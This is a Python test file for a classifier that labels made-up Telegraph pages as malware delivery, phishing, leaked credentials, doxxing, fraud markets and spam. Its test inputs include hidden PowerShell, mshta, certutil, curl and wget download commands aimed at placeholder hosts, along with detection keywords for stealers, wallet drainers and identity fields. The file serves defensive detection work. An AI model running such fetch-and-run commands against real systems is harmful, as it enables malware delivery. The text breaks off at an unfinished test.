"""Tests for the category rules (plan/classification-plan-2026-11-15.md, and
plan/rule-refinement-plan-2026-12-06.md for the rules of 6 December).

For each category: pages in the shape the survey counted get the label, and
the nearest wrong shape does not. Every page here is made up in that shape.
None holds a real account, address, key or person, and nothing here reads a
held-out page from known.txt.

The weights and word lists were first guesses for the labelled sample to
change, and the 200 development pages changed the first of them on 6
December. What is pinned is what each rule is for: the shapes its exists_for
line names, the nearest shape it must not take, and whether it decides alone.
"""

import base64

import pytest

from graphwatch.classify import body_hash, classify_page, computed_rules, link_targets, page_hrefs
from graphwatch.rules import (
    CATEGORIES,
    INTELLIGENCE,
    RULES,
    THRESHOLD,
    body_of,
    category_scores,
    goes_to_telegraph,
    is_archive_link,
    is_autologin_link,
    is_page_link,
    is_telegram_link,
    is_telegraph_link,
    labels_for,
    primary_label,
    score,
)
from graphwatch.telegraph import page_text

API_SAMPLE = "Hello,+world!"
SPOOF_TITLE = "www.tenable.com@agfc.harper18.workers.dev/"
# What redaction leaves where a secret was: the marker and 64 hex digits
SECRET = "SECRET{" + "a1b2c3d4" * 8 + "}"

# What a rule that counts only beside another is shown with: a line that makes
# one of the rules it names hit
BESIDE = {"password_label": "\nhttps://mega.nz/file/abc"}
OTHER_SECRET = "SECRET{" + "0f9e8d7c" * 8 + "}"
FILLER = "nothing of interest in this sentence at all. "
COMBO_LINES = [f"user{n}@mail.example.com:{SECRET}" for n in range(12)]
PASSWORD_LINES = [f"panel{n} password: {SECRET}" for n in range(10)]
ONION_V3 = "a2b3c4d5e6f7g2h3" * 3 + "a2b3c4d5" + ".onion"
ETH_ADDRESS = "0x" + "a1" * 20
# A hashed id as a segment of a link's path, which token_in_path counts
PATH_ID_LINKS = [f"https://shop.example.com/item/{SECRET}/view{n}" for n in range(12)]
PRICE_LINES = [f"Thing number {n} $ 1{n}.99" for n in range(10)]
SHOP_LINK = "https://shop.example.com/?tag=someone-20"


def classify(title: str, body, description: str = "", templated: bool = False):
    """The hits for one made-up page, computed rules included.

    body is the page's one piece of text, or its list of nodes when the page
    needs a link: the rules about where a page leads read the nodes. The
    calls are the ones classify.score_snapshot makes.
    """
    content = body if isinstance(body, list) else [body]
    text = page_text({"title": title, "description": description, "content": content})
    stored_body = body_of(title, description, text)
    digest = body_hash(stored_body) if templated else None
    hrefs, in_list = page_hrefs(content)
    computed = computed_rules(stored_body, digest, hrefs, in_list)
    return classify_page(title, description, text, computed, links=link_targets(content, text))


def labels(title: str, body: str, description: str = "", templated: bool = False):
    return labels_for(category_scores(classify(title, body, description, templated)))


def fired(hits) -> set[str]:
    return {hit.rule.name for hit in hits}


def b64(s: str) -> str:
    return base64.b64encode(s.encode("utf-8")).decode("ascii")


def link(href: str, words: str = "here") -> dict:
    """A link node: the words are the text, and the address is only in the href."""
    return {"tag": "a", "attrs": {"href": href}, "children": [words]}


def listed(*nodes) -> list[dict]:
    """The same nodes, each inside a list item."""
    return [{"tag": "ul", "children": [{"tag": "li", "children": [node]} for node in nodes]}]


def page_links_to(count: int, title: str = "Some-Title") -> list[dict]:
    """Relative links to other Telegraph pages, as /Some-Title-10-12-3."""
    return [link(f"/{title}-10-12-{n}", f"part {n} ") for n in range(1, count + 1)]


def priced(prices: int, links: list[str]) -> list:
    """A shop's page: lines with a price each, then a "buy" link to each address given."""
    return ["\n".join(PRICE_LINES[:prices]) + "\n", *(link(href, "buy ") for href in links)]


def site_links(count: int, sites: int, shown: bool = False) -> list[dict]:
    """Different links spread over a number of made-up sites. shown puts the
    address in the text too, the way a typed URL is stored."""
    urls = [f"https://site{n % sites}.example.com/page/{n}" for n in range(count)]
    return [link(url, url + "\n" if shown else f"book {n} ") for n, url in enumerate(urls)]


# Bytes that are not text, the same on every run, and what an encoder makes of them
OPAQUE_BYTES = bytes((n * 197 + 13) % 256 for n in range(72))
OPAQUE_BASE64 = base64.b64encode(OPAQUE_BYTES).decode("ascii")


# --------------------------------------------------------------------------
# the table
# --------------------------------------------------------------------------


def test_there_are_sixteen_categories_in_the_planned_order():
    # encoded_blob and telegraph_funnel were decided on 5 and 6 December
    # (plan/rule-refinement-plan-2026-12-06.md, section 8)
    assert CATEGORIES == (
        "resolver",
        "template_spam",
        "pointer",
        "encoded_blob",
        "leaked_credentials",
        "proxy_list",
        "malware_delivery",
        "fraud_market",
        "crypto_lure",
        "phishing",
        "doxx",
        "telegram_funnel",
        "telegraph_funnel",
        "seo_spam",
        "placeholder",
        "prose",
    )


def test_ten_categories_are_intelligence_and_six_are_noise():
    assert INTELLIGENCE <= set(CATEGORIES)
    assert len(INTELLIGENCE) == 10
    assert set(CATEGORIES) - INTELLIGENCE == {
        "template_spam",
        "telegram_funnel",
        "telegraph_funnel",
        "seo_spam",
        "placeholder",
        "prose",
    }


def test_every_category_can_reach_the_threshold():
    # A category whose positive weights sum below 4 could never be a label.
    for category in CATEGORIES:
        best = sum(r.weight for r in RULES if r.category == category and r.weight > 0)
        assert best >= THRESHOLD, category


# --------------------------------------------------------------------------
# one rule at a time: what a weak rule scores alone, the shapes a rule takes
# and the nearest shape it leaves
# --------------------------------------------------------------------------

@pytest.mark.parametrize(
    "rule, category, body, weight",
    [
        ("ip_in_short_body", "pointer", "the resolver at 8.8.8.8 is run by Google", 3),
        ("tunnel_host", "pointer", "the panel moved to abc123.trycloudflare.com today", 3),
        ("encoded_body", "pointer", b64("just some ordinary words"), 3),
        ("raw_paste_link", "pointer", "config: https://pastebin.com/raw/Ab12Cd34", 2),
        ("some_secrets", "leaked_credentials", "\n".join(PASSWORD_LINES[:3]), 2),
        # Decided 22 November: a numeric id hashed as a card number looks the same.
        ("token_in_path", "leaked_credentials", f"write to me https://dating.example.com/l/{SECRET}/open", 2),
        # Decided 6 December: and that one fact is counted once. Twelve such
        # links were token_in_path and many_secrets, a label, on 132 pages
        ("token_in_path", "leaked_credentials", "\n".join(PATH_ID_LINKS), 2),
        ("proxy_config_keys", "proxy_list", '{"server": "vpn.example.org", "port": 443, "method": "aes-256-gcm"}', 2),
        ("single_ip_port", "proxy_list", "Test configuration: 149.154.167.40:443 DC 2", 1),
        ("run_command", "malware_delivery", "open a terminal and run PowerShell -w hidden ./fix.dat", 3),
        # password_label has no row here: it counts only beside a link to a
        # file (the rows of test_weak_rules_of_one_category_together_make_the_label
        # and of the nearest shapes)
        ("archive_link", "malware_delivery", "https://files.example.com/book.zip", 2),
        ("file_host_link", "malware_delivery", "the book is at https://mega.nz/file/abc", 1),
        ("onion_address", "fraud_market", f"mirror: http://{ONION_V3}/", 3),
        ("card_terms", "fraud_market", "selling CVV, fresh every day", 3),
        ("stealer_terms", "fraud_market", "a new Stealer was found in the wild", 2),
        ("drainer_terms", "crypto_lure", "Airdrop next week, do not miss it", 3),
        ("wallet_address", "crypto_lure", f"donations: {ETH_ADDRESS}", 2),
        ("free_host_link", "phishing", "verify at https://login-check.pages.dev", 2),
        ("shortener_link", "phishing", "details: https://bit.ly/3abcde", 1),
        # doxx: counted, never excerpted, so these pages are field names and zeros
        # and since 6 December a field name with a value behind it
        ("identity_passport", "doxx", "Паспорт: 0000 000000", 2),
        ("identity_registration", "doxx", "Прописка: город, улица, дом 0", 2),
        ("identity_birth_date", "doxx", "Дата рождения: 00.00.0000", 2),
        ("identity_address", "doxx", "Адрес проживания: город, улица, дом 0", 2),
        ("telegram_invite", "telegram_funnel", "join https://t.me/+AbCdEfGhIjKlMnOp", 2),
        ("telegram_bot_link", "telegram_funnel", "write https://t.me/SomeShopBot", 2),
        ("telegram_handle", "telegram_funnel", "write to @some_handle", 1),
        ("adult_ad_terms", "telegram_funnel", "Слив каждый день", 1),
        # A plain channel link is every link the page has, and is still two
        # points short: a person sharing one channel is not an advert
        ("telegram_only_links", "telegram_funnel", [link("https://t.me/somenews", "our channel")], 2),
        ("casino_terms", "seo_spam", "Казино онлайн: бонус каждый день", 3),
    ],
)
def test_a_rule_that_needs_company_scores_its_weight_alone(rule, category, body, weight):
    # The category is written out here: which label a weak rule counts
    # towards is a decision, and reading it from the table would pin nothing.
    hits = classify("note", body)
    assert rule in fired(hits)
    assert category_scores(hits)[category] == weight


@pytest.mark.parametrize(
    "rule, shape",
    [
        ("tunnel_host", "gate.example.workers.dev"),
        ("tunnel_host", "1a2b-3c4d.ngrok-free.app"),
        ("tunnel_host", "myhome.duckdns.org"),
        ("raw_paste_link", "https://raw.githubusercontent.com/user/repo/main/hosts.txt"),
        ("run_command", "mshta https://files.example.com/a"),
        ("run_command", "certutil -urlcache -f https://files.example.com/a"),
        ("run_command", "curl -s https://files.example.com/a"),
        ("run_command", "wget https://files.example.com/a"),
        ("file_host_link", "https://www.mediafire.com/file/abc123/book"),
        ("file_host_link", "https://github.com/user/tool/releases/download/v1/tool"),
        ("password_label", "pass: x"),
        ("password_label", "PASSCODE=x"),
        ("password_label", "pwd - x"),
        ("password_label", "Пароль: x"),
        ("password_label", "пароля \u2014 x"),  # the genitive, and a long dash
        ("password_label", "contraseña: x"),
        ("password_label", "senha: x"),
        ("password_label", "mot de passe : x"),
        ("password_label", "password   \u2013 x"),  # three spaces at most
        ("password_label", "pass-2026"),
        ("password_label", "password -x"),
        # A hyphen right before a value that redaction hashed: the S of the
        # marker is a letter, and this is the one hyphen shape redact.py
        # itself reads as a password (73 pages on the backup of 23 November)
        ("password_label", f"пароль-{SECRET}"),
        ("password_label", f"pass-{SECRET}"),
        ("password_label", "password \t: x"),  # a tab is space on the label's line
        ("onion_address", "a2b3c4d5e6f7g2h3.onion"),
        ("card_terms", "fullz"),
        ("stealer_terms", "lumma"),
        ("stealer_terms", "vidar"),
        ("drainer_terms", "seed phrase"),
        ("drainer_terms", "WalletConnect"),
        ("drainer_terms", "drainer"),
        # three of the words, the same one or not
        ("drainer_terms_repeated", "Airdrop, airdrop and AIRDROP"),
        ("drainer_terms_repeated", "seed phrase, MetaMask, Trust Wallet"),
        ("session_token_json", f'"session_token": "{SECRET}"'),
        ("session_token_json", '"refreshToken":"eyJmYWtlIjoibWFkZSB1cCJ9"'),
        ("session_token_json", f'"ID_TOKEN" : "{SECRET}"'),
        ("identity_passport", "паспорт серия 00 00"),
        ("identity_passport", "Паспорт" + "x" * 30 + "00"),  # the value within 30 characters
        ("identity_birth_date", "дата рождения 00/00/0000"),
        ("identity_birth_date", "Дата рождения - 0 января"),
        ("identity_birth_date", "дата рождения:\n00-00-0000"),
        ("wallet_address", "T" + "Zz9" * 11),
        ("wallet_address", "bc1q" + "x0" * 19),
        ("free_host_link", "login-check.web.app"),
        ("free_host_link", "login-check.netlify.app"),
        ("free_host_link", "login-check.github.io"),
        ("telegram_invite", "https://t.me/joinchat/AbCdEfGhIjKlMnOp"),
        ("telegram_handle", "@abcde"),  # five characters, the shortest Telegram allows
    ],
)
def test_a_rule_takes_each_shape_its_reason_names(rule, shape):
    # The shapes a rule's exists_for line, its pattern comment or the plan's
    # rule table names. The table above holds the first of each. A rule that
    # counts only beside another is shown beside it.
    company = BESIDE.get(rule, "")
    assert rule in fired(classify("note", f"look: {shape} today{company}"))


@pytest.mark.parametrize(
    "rule, body",
    [
        ("tracking_url_body", "https://shop.example.com/item?id=12345"),
        # words after the URL, so the body is not one URL (found by the review)
        ("tracking_url_body", "https://example.com/r?d=" + "a1b2c3d4" * 4 + "\nsee you there"),
        ("tunnel_host", "get a tunnel at https://ngrok.io/download"),
        ("raw_paste_link", "the paste: https://pastebin.com/Ab12Cd34"),
        ("telegram_api_pair", "api_id: 1234567"),
        # the hash is 450 characters after the id, and the pair is within 200
        ("telegram_api_pair", f"api_id: 1234567\n{FILLER * 10}\napi_hash: {SECRET}"),
        # the token is in the query, not in the path
        ("token_in_path", f"https://shop.example.com/item?ref=/{SECRET}"),
        # the token is the credentials before the host (found by the review)
        ("token_in_path", f"http://{SECRET}@8.8.8.8:8080/list"),
        # --- the pattern rules of 6 December ---
        # A hashed id in a link's path is token_in_path's and nobody else's
        ("some_secrets", "\n".join(PATH_ID_LINKS[:3])),
        ("many_secrets", "\n".join(PATH_ID_LINKS)),
        ("some_secrets", "\n".join(f"see /{SECRET} and ?next=/{OTHER_SECRET}" for _ in range(6))),
        ("session_token_json", '"access_token": "see the documentation"'),
        ("session_token_json", f"access_token = {SECRET}"),  # not a JSON key
        ("session_token_json", f'"token": "{SECRET}"'),  # any token: a CSRF token is one too
        ("session_token_json", f'"csrf_token": "{SECRET}"'),
        ("session_token_json", f'"access_token":     "{SECRET}"'),  # five spaces
        ("session_token_json", f'"access_token"     : "{SECRET}"'),  # and five before the colon
        # the key is a name in a program: the long s that IGNORECASE takes
        # for an s outside ASCII is not in one
        ("session_token_json", f'"acceſs_token": "{SECRET}"'),
        ("price_list", "\n".join(PRICE_LINES[:9])),
        ("price_list", "\n".join(f"Lot {n} $12345{n}.00" for n in range(10))),  # six digits of dollars
        ("price_list", "\n".join(f"Thing {n} $1{n}" for n in range(10))),  # no cents
        ("price_list", "\n".join(f"Rate {n}: $1{n}.995" for n in range(10))),  # three decimals: a rate
        ("price_list", "\n".join(f"Thing {n} 1{n}.99 USD" for n in range(10))),
        ("price_list", "\n".join(f"Thing {n} $  1{n}.99" for n in range(10))),  # two spaces
        ("price_list_repeated_link", priced(4, [SHOP_LINK] * 5)),
        ("price_list_repeated_link", priced(5, [SHOP_LINK] * 4)),
        # five links, and no two alike: an article that cites its sources
        ("price_list_repeated_link", priced(5, [f"{SHOP_LINK}&item={n}" for n in range(5)])),
        ("price_list_repeated_link", priced(5, ["/Some-Title-10-12"] * 5)),  # not a link out
        ("price_list_repeated_link", ["\n".join(f"Thing {n} 1{n}.99" for n in range(5)), *(link(SHOP_LINK) for _ in range(5))]),
        ("password_label", "I forgot my password again"),
        ("password_label", "the compass: north"),
        ("password_label", "bypass - the filter"),
        # A hyphen between the word and a letter joins two words. On the
        # backup of 23 November 26 of the rule's 377 new labels were such
        # compounds, 22 of them one setting on a data sheet
        ("password_label", "a two-pass-encode with pass-through audio"),
        ("password_label", "Pass-The-Parcel"),
        ("password_label", "https://forum.example.com/t/password-managers-compared/7"),
        ("password_label", "пароль-фраза"),
        ("password_label", "passwords: many"),
        ("password_label", "passport: 0000"),
        ("password_label", "перепароль: x"),
        ("password_label", "password    : x"),  # four spaces
        ("password_label", "password    - x"),
        # The separator is on the label's own line. A line that ends in the
        # word, over a list that starts with "- ", is not a label: 9 pages
        # on the backup of 23 November hit only that way, none labelled by it
        ("password_label", "password\n: x"),
        ("password_label", "everyone forgets a pass\n- milk"),
        # a letter behind the hyphen that only starts like the marker
        ("password_label", "pass-SECRETS of the trade"),
        # Decided 6 December: a password opens a file, so the rule counts only
        # beside a link to one. Alone it is not a hit, and a command to run
        # is not a file: that pair was a label on 9 pages of the backup of
        # 23 November, a guide and an install log among them
        ("password_label", f"the Password: {SECRET}"),
        ("password_label", "open a terminal and run PowerShell -w hidden ./fix.dat\nthe admin password: x"),
        ("password_label", "password: x, and write to https://t.me/somenews"),  # a link, but not to a file
        ("drainer_terms_repeated", "Airdrop today and an airdrop tomorrow"),
        ("identity_passport", "нужен паспорт и фото"),  # a word in a sentence, no value
        ("identity_passport", "паспорт: 0"),
        ("identity_passport", "паспорт" + "x" * 31 + "00"),
        ("identity_passport", "паспорт\n0000 000000"),  # the value is on the field's own line
        ("identity_birth_date", "дата рождения не указана"),
        # a year alone: a day or a month is one or two digits and a separator
        ("identity_birth_date", "дата рождения: 1990 год"),
        ("identity_birth_date", "дата рождения" + "." * 7 + "00.00"),
        # the ss:// inside wss:// is not a proxy scheme
        ("proxy_uri", "connect to wss://example.com/ws"),
        # server= has to be in the link's own query (the first found by the review)
        ("telegram_proxy_link", "server= is missing here: https://t.me/proxy?port=443"),
        ("telegram_proxy_link", "https://t.me/proxy?port=443 has no server=8.8.8.8 in it"),
        ("run_command", "I use curl and wget every day"),
        ("onion_address", "mirror: http://abcd" + ONION_V3),  # 60 characters, not 16 or 56
        ("card_terms", "the xcvv model and the cvvz model"),
        ("wallet_address", "sent, see transaction 0x" + "a1" * 32),  # 64 hex digits, not 40
        ("free_host_link", "host the site on https://pages.dev for free"),
        # A comment in rules.py names this one: habit.ly/ is not bit.ly/
        ("shortener_link", "read https://habit.ly/tips"),
        ("telegram_invite", "our channel: https://t.me/somenews"),
        ("telegram_bot_link", "our channel: https://t.me/robotics_news"),
        ("telegram_handle", "write to @abcd"),  # one character short
        ("telegram_handle", "mail me at someone@example.com"),
        # --- the rules about where a page leads (6 December) ---
        ("telegraph_link_chain", page_links_to(9)),  # one link short
        # ten page links among 21: under half of where the page leads
        ("telegraph_link_chain", page_links_to(10) + site_links(11, 11)),
        # relative, but a picture and a section of some site, not page paths
        ("telegraph_link_chain", [link(f"/file/{n}abc.jpg") for n in range(6)] + [link(f"/news/{n}") for n in range(6)]),
        ("telegraph_hop", page_links_to(10)),  # ten is a chain, not a hop
        ("telegraph_hop", page_links_to(1) + [link("https://shop.example.com/")]),
        ("telegraph_hop", ["x" * 201, *page_links_to(1)]),  # 201 characters and a link on
        # Audit, section d: a chapter that links to its next part is prose
        ("telegraph_hop", [FILLER * 20, link("/Story-part-two-11-05-2", "next part")]),
        ("telegraph_hop", "https://telegra.ph/Some-Title-10-12 is where the rest is"),
        ("telegraph_hop", "https://telegra.ph.example.com/Some-Title-10-12"),
        # one address, and not of a page: a picture's path has two parts and
        # a query is not part of a path
        ("telegraph_hop", "telegra.ph/file/abc.jpg"),
        ("telegraph_hop", "telegra.ph/Some-Title-10-12?x=1"),
        ("telegram_only_links", [link("https://t.me/somenews"), link("https://shop.example.com/")]),
        ("telegram_only_links", ["x" * 997, link("https://t.me/somenews")]),  # 1,001 characters
        ("telegram_only_links", "join https://t.me/somenews"),  # typed, and no link behind it
        ("telegram_only_links", [link("https://t.me.example.com/somenews")]),
        ("link_farm", site_links(39, 39)),
        ("link_farm", site_links(40, 9)),
        ("link_farm", [link("https://site.example.com/page")] * 40 + site_links(9, 9)),  # 10 links, not 49
        # Audit, section d: a reference list keeps its links in list items
        ("link_farm", listed(*site_links(40, 40))),
        ("link_farm", listed(*site_links(20, 20)) + site_links(40, 40)[20:]),  # half of them
        ("link_list_body", site_links(19, 2, shown=True)),
        ("link_list_body", site_links(20, 2)),  # the body is words, the addresses are behind them
        ("link_list_body", listed(*site_links(20, 2, shown=True))),
        ("link_list_body", [FILLER * 40, *site_links(20, 2, shown=True)]),  # under 70% of the body
        ("affiliate_stub", [link("https://track.example.com/?a=12&c=34", "open me")]),
        ("affiliate_stub", [link("https://track.example.com/?a=12&c=34&o=x56", "open me")]),
        ("affiliate_stub", [link("https://track.example.com/?a=12&c=34&o=56", "x" * 20)]),
        ("affiliate_stub", [link("https://track.example.com/?a=12&c=34&o=56", "open me"), link("https://example.com/")]),
        ("affiliate_stub", [link("https://t.me/someshopbot?a=12&c=34&o=56", "open me")]),
        ("affiliate_stub", [link("https://telegra.ph/Some-Title-10-12?a=12&c=34&o=56", "open me")]),
        ("affiliate_stub", [link("https://track.example.com/?a=12&c=34&o=56&pad=" + "x" * 2000, "open me")]),
        ("opaque_body", OPAQUE_BASE64[:63]),  # one character short
        ("opaque_body", b64(FILLER * 3)),  # an encoded sentence is text
        ("opaque_body", "A" * 96),  # filler: one symbol
        ("opaque_body", "0123456789" * 10),  # hex digits, ten different ones
        ("opaque_body", OPAQUE_BASE64 + " and a line after it"),
        ("opaque_body", OPAQUE_BASE64[:40] + "\n" + OPAQUE_BASE64[40:]),  # a piece under 60 characters
        # hashed secrets are the leaked rules' business, and the marker's
        # braces are base85 characters
        ("opaque_body", base64.b85encode(OPAQUE_BYTES).decode("ascii") + SECRET),
        ("opaque_body", OPAQUE_BASE64[:-1] + "я"),
        # a no-break space is not how an encoder wraps a line
        ("opaque_body", OPAQUE_BASE64[:64] + "\u00a0" + OPAQUE_BASE64[64:]),
        ("opaque_body", OPAQUE_BASE64 + ".,"),  # in no encoding's alphabet
    ],
)
def test_a_rule_leaves_the_nearest_shape_that_is_not_its_own(rule, body):
    assert rule not in fired(classify("note", body))


@pytest.mark.parametrize(
    "category, body",
    [
        ("malware_delivery", "powershell -w hidden iwr https://mega.nz/file/abc -o a.dat"),
        # The password of an archive beside the link to it (3 + 2), or beside
        # a file host (3 + 1) with the address behind the words
        ("malware_delivery", f"https://files.example.com/book.rar\nпароль: {SECRET}"),
        ("malware_delivery", [link("https://mega.nz/file/abc", "the file"), f" pass: {SECRET}"]),
        ("fraud_market", "carding guide, redline logs for sale"),
        ("crypto_lure", f"claim the airdrop, send gas to {ETH_ADDRESS}"),
        # Decided 6 December: a page that says it three times is a lure with
        # no address on it (3 + 1)
        ("crypto_lure", "Airdrop for holders. The airdrop rules. Airdrop dates"),
        ("doxx", "Паспорт: 0000 000000\nДата рождения: 00.00.0000"),
        ("telegram_funnel", "слив в канале https://t.me/+AbCdEfGhIjKlMnOp пиши @some_handle"),
        # Decision 3: a name over invite links and nothing else. The address
        # is behind the words, so it takes the link rule to see it
        ("telegram_funnel", ["new here, 24 ", link("https://t.me/+AbCdEfGhIjKlMnOp", "write"), link("https://t.me/+AbCdEfGhIjKlMnOp", "to me")]),
        ("telegram_funnel", [link("tg://resolve?domain=someshopbot", "open"), " @some_handle слив"]),
    ],
)
def test_weak_rules_of_one_category_together_make_the_label(category, body):
    assert category in labels("note", body)


def test_the_same_identity_field_twice_is_still_one_field():
    scores = category_scores(classify("x", "паспорт старый 0000, паспорт новый 0000"))
    assert scores["doxx"] == 2


def test_a_doxx_hit_keeps_the_name_of_the_field_and_nothing_of_the_person():
    # Counted, never excerpted: the evidence is stored and printed by --explain.
    # The registration pattern is the stem, so its evidence stops before the ending.
    # The passport and birth-date patterns look for a value behind the field
    # name since 6 December, and must not take it into the match.
    body = (
        "Паспорт: 0000 000000\nПрописка: город, улица, дом 0\n"
        "Дата рождения: 00.00.0000\nАдрес проживания: город, улица, дом 0"
    )
    evidence = {h.rule.name: h.evidence for h in classify("x", body) if h.rule.category == "doxx"}
    assert evidence == {
        "identity_passport": "Паспорт",
        "identity_registration": "Прописк",
        "identity_birth_date": "Дата рождения",
        "identity_address": "Адрес проживания",
    }


# --------------------------------------------------------------------------
# resolver: unchanged, and first in the order
# --------------------------------------------------------------------------


def test_the_spoof_page_is_a_resolver_first():
    found = labels(SPOOF_TITLE, API_SAMPLE, API_SAMPLE)
    assert found[0] == "resolver"
    assert primary_label(found) == "resolver"


def test_a_combo_dump_is_not_a_resolver():
    hits = classify("Accounts", "\n".join(COMBO_LINES[:5]))
    assert score(hits) < THRESHOLD
    assert "resolver" not in labels_for(category_scores(hits))


# --------------------------------------------------------------------------
# template_spam
# --------------------------------------------------------------------------

SQUATTER_BODY = (
    "https://t.me/+YztOEovieQIzZjY8 exploits, malware, RATs, steallers and other "
    "stuff https://t.me/+YztOEovieQIzZjY8 https://t.me/+YztOEovieQIzZjY8"
)


def test_a_templated_advert_is_template_spam_whatever_words_it_uses():
    found = labels("Cobalt-Strike", SQUATTER_BODY, templated=True)
    assert primary_label(found) == "template_spam"


def test_the_same_advert_under_one_title_is_not_template_spam():
    assert "template_spam" not in labels("Cobalt-Strike", SQUATTER_BODY)


# --------------------------------------------------------------------------
# pointer
# --------------------------------------------------------------------------

HOST_OF_79 = "a" * 33 + "." + "b" * 33 + ".example.com"


@pytest.mark.parametrize(
    "body",
    [
        "8.8.8.8",
        "updates.example-cdn.com:8443",
        "https://updates.example-cdn.com",
        "http://updates.example-cdn.com:8080/",
        HOST_OF_79,
    ],
)
def test_a_body_that_is_one_address_is_a_pointer(body):
    hits = classify("note", body)
    assert "bare_pointer_body" in fired(hits)
    assert "pointer" in labels_for(category_scores(hits))


@pytest.mark.parametrize(
    "body",
    [
        # Decided 22 November: a pointer is a server address, not a link to share.
        "https://t.me/somenews",
        "https://updates.example-cdn.com/#top",
        "https://updates.example-cdn.com?v=2",
        "the resolver at 8.8.8.8 is run by Google",
        "8.8.8.8 is the resolver I use",
        "192.168.1.64",
        "a" + HOST_OF_79,
    ],
)
def test_a_body_that_is_not_one_short_public_address_is_not_a_pointer(body):
    hits = classify("note", body)
    assert "bare_pointer_body" not in fired(hits)
    assert "pointer" not in labels_for(category_scores(hits))


@pytest.mark.parametrize(
    "body, counted",
    [
        ("the gate:\n8.8.8.8", True),  # two lines are still one short body
        (FILLER * 6 + "8.8.8.8", False),
        ("the router is at 192.168.1.64", False),
    ],
)
def test_an_ip_counts_only_when_it_is_public_and_the_body_is_short(body, counted):
    assert ("ip_in_short_body" in fired(classify("note", body))) is counted


def test_a_body_of_199_characters_is_short_and_one_of_200_is_not():
    assert "ip_in_short_body" in fired(classify("note", "8.8.8.8 " + "x" * 191))
    assert "ip_in_short_body" not in fired(classify("note", "8.8.8.8 " + "x" * 192))


@pytest.mark.parametrize(
    "body, counted",
    [
        (b64("8.8.8.8"), True),  # twelve characters with its padding
        ("382e382e382e38", True),  # the same address in hex
        ("HAXDQLRYFY4A", True),  # and in base32
        ("Congratulations", False),
        (b64("just some ordinary words") + " and a line after it", False),
    ],
)
def test_an_encoded_body_is_one_whole_token_that_decodes_to_text(body, counted):
    assert ("encoded_body" in fired(classify("note", body))) is counted


def test_an_encoded_address_posted_through_the_api_is_a_pointer():
    body = b64("https://updates.example-cdn.com/gate")  # encoded, a path does not matter
    hits = classify("note", body, API_SAMPLE)
    assert {"encoded_body", "api_sample_page"} <= fired(hits)
    assert "pointer" in labels_for(category_scores(hits))


def test_a_dating_autologin_url_is_not_a_pointer():
    body = f"https://m.dating.example.com/autologin/?key={SECRET}&loc=en"
    hits = classify("Katya", body)
    assert category_scores(hits)["pointer"] == -3
    assert labels_for(category_scores(hits)) == ["leaked_credentials"]


def test_a_long_tracking_url_takes_the_penalty():
    body = "https://click.example.com/r?campaign=" + "a1b2c3d4" * 4
    hits = classify("note", body)
    assert "tracking_url_body" in fired(hits)
    assert category_scores(hits)["pointer"] < 0


# --------------------------------------------------------------------------
# leaked_credentials
# --------------------------------------------------------------------------


@pytest.mark.parametrize(
    "rule, label, body",
    [
        ("combo_lines", "leaked_credentials", "\n".join(COMBO_LINES[:3])),
        ("many_secrets", "leaked_credentials", "\n".join(PASSWORD_LINES)),
        ("telegram_session", "leaked_credentials", f'WARNING_BANNER\n"dc2_auth_key": "{SECRET}",\n"user_auth": 1'),
        ("telegram_api_pair", "leaked_credentials", f"api_id: 1234567\napi_hash: {SECRET}"),
        ("telegram_api_pair", "leaked_credentials", f"api_hash = {SECRET}\napi_id = 1234567"),
        ("autologin_link", "leaked_credentials", f"write to me https://dating.example.com/in?u=7&token={SECRET}"),
        # Found by the review: the rule has to read a URL to the end of its fragment.
        ("autologin_link", "leaked_credentials", f"https://d.example.com/#access_token={SECRET}"),
        # --- the pattern rules of 6 December ---
        # A session as a JSON value: hashed at ingest, or a JWT left in clear
        ("session_token_json", "leaked_credentials", f'{{"user": 7, "access_token": "{SECRET}", "expires": 3600}}'),
        ("session_token_json", "leaked_credentials", '{"accessToken":"eyJmYWtlIjoibWFkZSB1cCJ9.eyJtYWRlIjoidXAifQ.c2ln"}'),
        ("price_list", "seo_spam", "\n".join(PRICE_LINES)),
        ("price_list", "seo_spam", " ".join(f"$1{n},50" for n in range(10))),
        ("price_list", "seo_spam", " ".join(f"${n}2345.00/" for n in range(10))),
        # Audit, section d: half as many prices over one link out behind
        # every "buy". The addresses are behind the words
        ("price_list_repeated_link", "seo_spam", priced(5, [SHOP_LINK] * 5)),
        ("price_list_repeated_link", "seo_spam", priced(9, [SHOP_LINK] * 5 + ["https://example.com/about"])),
        # --- the rules about where a page leads (6 December) ---
        ("telegraph_link_chain", "telegraph_funnel", ["more: ", *page_links_to(10)]),
        ("telegraph_link_chain", "telegraph_funnel", page_links_to(18) + site_links(18, 3)),  # exactly half
        ("telegraph_hop", "telegraph_funnel", ["the rest is ", link("/Some-Title-10-12", "here")]),
        ("telegraph_hop", "telegraph_funnel", [link("https://telegra.ph/Some-Title-10-12-3/", "open")]),
        ("telegraph_hop", "telegraph_funnel", ["x" * 100, *page_links_to(9)]),  # up to nine links
        # typed and never made a link: the whole body is the address
        ("telegraph_hop", "telegraph_funnel", "telegra.ph/Some-Title-10-12"),
        ("telegraph_hop", "telegraph_funnel", "HTTPS://WWW.TELEGRA.PH/Some-Title-10-12/"),
        ("link_farm", "seo_spam", site_links(40, 10)),
        ("link_farm", "seo_spam", listed(*site_links(19, 19)) + site_links(40, 40)[19:]),  # under half are listed
        ("link_list_body", "seo_spam", site_links(20, 2, shown=True)),
        ("link_list_body", "seo_spam", site_links(26, 1, shown=True)),  # any number of sites
        # Audit, section d: a word over a redirect link is an advert first
        # and a placeholder second
        ("affiliate_stub", "seo_spam", [link("https://track.example.com/?a=12&c=34&o=56", "open me")]),
        ("affiliate_stub", "seo_spam", [link("http://track.example.com/go.php?offer=7&name=x&aff=120&sub=4", "")]),
        ("opaque_body", "encoded_blob", OPAQUE_BASE64),
        ("opaque_body", "encoded_blob", OPAQUE_BASE64.replace("+", "-").replace("/", "_").rstrip("=")),
        ("opaque_body", "encoded_blob", OPAQUE_BYTES.hex()),
        ("opaque_body", "encoded_blob", OPAQUE_BYTES.hex().upper()),
        ("opaque_body", "encoded_blob", base64.b85encode(OPAQUE_BYTES).decode("ascii")),
        # wrapped the way an encoder wraps: lines of 64, and a short last one
        ("opaque_body", "encoded_blob", OPAQUE_BASE64[:64] + "\n" + OPAQUE_BASE64[64:]),
        # encoded twice: the first decoding is text, and that text is a run again
        ("opaque_body", "encoded_blob", b64(OPAQUE_BASE64)),
        ("long_text_no_link", "prose", FILLER * 17),  # 765 characters
        # Audit, section d: a chapter with a link to its next part is still
        # prose. A link to another Telegraph page is not a link out
        ("long_text_no_link", "prose", [FILLER * 20, link("/Story-part-two-11-05-2", "next part")]),
    ],
)
